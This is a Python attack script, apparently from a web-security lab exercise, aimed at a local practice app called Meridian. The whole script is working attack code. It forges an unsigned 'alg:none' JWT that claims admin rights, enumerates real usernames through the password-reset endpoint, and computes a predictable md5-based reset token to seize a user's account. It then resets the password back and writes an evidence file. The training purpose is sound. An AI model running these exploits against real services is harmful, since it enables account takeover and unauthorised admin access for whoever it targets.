#!/usr/bin/env python3
"""Part 1: attacks on Meridian's authentication (http://127.0.0.1:5001).

Reproduces, with plain HTTP, exactly what you would do in Burp:
  step 2-3  forge an alg:none JWT that names you as admin, use it on whoami
  step 4    username enumeration via /auth/forgot/
  step 5    compute the reset token (it is md5(username + "reset")[:8]) and
            reset jdoe's password without ever asking Meridian for the token

Run:  python attacks/part1_meridian.py
It prints a transcript and writes evidence/part1_meridian.md.
"""
import base64
import hashlib
import json
import sys
import urllib.error
import urllib.parse
import urllib.request

BASE = "http://127.0.0.1:5001"
OUT = []


def log(line=""):
    print(line)
    OUT.append(line)


def b64url(raw: bytes) -> str:
    return base64.urlsafe_b64encode(raw).rstrip(b"=").decode()


def b64url_decode(seg: str) -> bytes:
    return base64.urlsafe_b64decode(seg + "=" * (-len(seg) % 4))


def http(method, path, data=None, headers=None, form=True):
    url = BASE + path
    body = None
    headers = dict(headers or {})
    if data is not None:
        if form:
            body = urllib.parse.urlencode(data).encode()
            headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
        else:
            body = json.dumps(data).encode()
            headers.setdefault("Content-Type", "application/json")
    req = urllib.request.Request(url, data=body, headers=headers, method=method)
    try:
        r = urllib.request.urlopen(req, timeout=8)
        return r.status, r.read().decode(errors="replace")
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode(errors="replace")


def section(title):
    log("\n" + "=" * 72)
    log(title)
    log("=" * 72)


def main():
    # ---- step 1: look at a real token -------------------------------------
    section("STEP 1 — a real token (jdoe / Client1234!)")
    st, body = http("POST", "/api/token/",
                    {"username": "jdoe", "password": "Client1234!"})
    log(f"POST /api/token/  -> {st}")
    try:
        token = json.loads(body)["token"]
    except Exception:
        log("Could not get a token; is Meridian up on :5001?")
        log(body)
        return 1
    h, p, s = token.split(".")
    log(f"header : {b64url_decode(h).decode()}")
    log(f"payload: {b64url_decode(p).decode()}")
    log(f"signature present: {bool(s)}")

    # ---- step 2-3: forge an alg:none token naming admin -------------------
    section("STEP 2-3 — forge alg:none token as admin, call /api/whoami/")
    header = {"alg": "none", "typ": "JWT"}
    payload = {"user": "admin", "is_staff": True, "exp": 9999999999}
    forged = b64url(json.dumps(header, separators=(",", ":")).encode()) + "." + \
             b64url(json.dumps(payload, separators=(",", ":")).encode()) + "."
    log(f"forged token: {forged}")
    st, body = http("GET", "/api/whoami/",
                    headers={"Authorization": "Bearer " + forged})
    log(f"GET /api/whoami/ (Bearer forged) -> {st}")
    log(body.strip())
    log(">>> " + ("SUCCESS: accepted as admin without the key"
                  if st == 200 and "admin" in body else
                  "refused (this is what the FIXED server should do)"))

    # ---- step 4: username enumeration ------------------------------------
    section("STEP 4 — username enumeration via /auth/forgot/")
    names = ["jdoe", "admin", "rmasri", "tokafor", "mkhoury",
             "nope_zzz", "ghost", "testuser", "root", "jane"]
    real = []
    for n in names:
        st, body = http("POST", "/auth/forgot/", {"username": n})
        exists = st == 200
        if exists:
            real.append(n)
        log(f"  {n:10s} -> {st}  {body.strip()[:70]}")
    log(f">>> real accounts (answer differs for real vs made-up): {real}")

    # ---- step 5: compute the reset token and reset jdoe ------------------
    section("STEP 5 — compute reset token = md5(username + 'reset')[:8]")
    for n in ("jdoe", "admin"):
        st, body = http("POST", "/auth/forgot/", {"username": n})
        served = json.loads(body).get("reset_token")
        computed = hashlib.md5((n + "reset").encode()).hexdigest()[:8]
        log(f"  {n:6s}: served={served}  computed={computed}  "
            f"{'MATCH' if served == computed else 'differ'}")

    computed = hashlib.md5(("jdoe" + "reset").encode()).hexdigest()[:8]
    log(f"\nReset jdoe with the COMPUTED token {computed} (never asked for it):")
    st, body = http("POST", "/auth/reset/",
                    {"username": "jdoe", "token": computed,
                     "new_password": "Pwned1234!"})
    log(f"POST /auth/reset/ -> {st}  {body.strip()[:120]}")
    st, body = http("POST", "/api/token/",
                    {"username": "jdoe", "password": "Pwned1234!"})
    log(f"login jdoe with new password -> {st}  "
        f"{'got a token' if st == 200 else body.strip()[:80]}")

    # be polite: put it back
    back = hashlib.md5(("jdoe" + "reset").encode()).hexdigest()[:8]
    http("POST", "/auth/reset/", {"username": "jdoe", "token": back,
                                  "new_password": "Client1234!"})
    log("restored jdoe's password to Client1234!")

    with open("evidence/part1_meridian.md", "w") as f:
        f.write("# Part 1 evidence — Meridian authentication\n\n```\n")
        f.write("\n".join(OUT))
        f.write("\n```\n")
    log("\nwrote evidence/part1_meridian.md")
    return 0


if __name__ == "__main__":
    sys.exit(main())
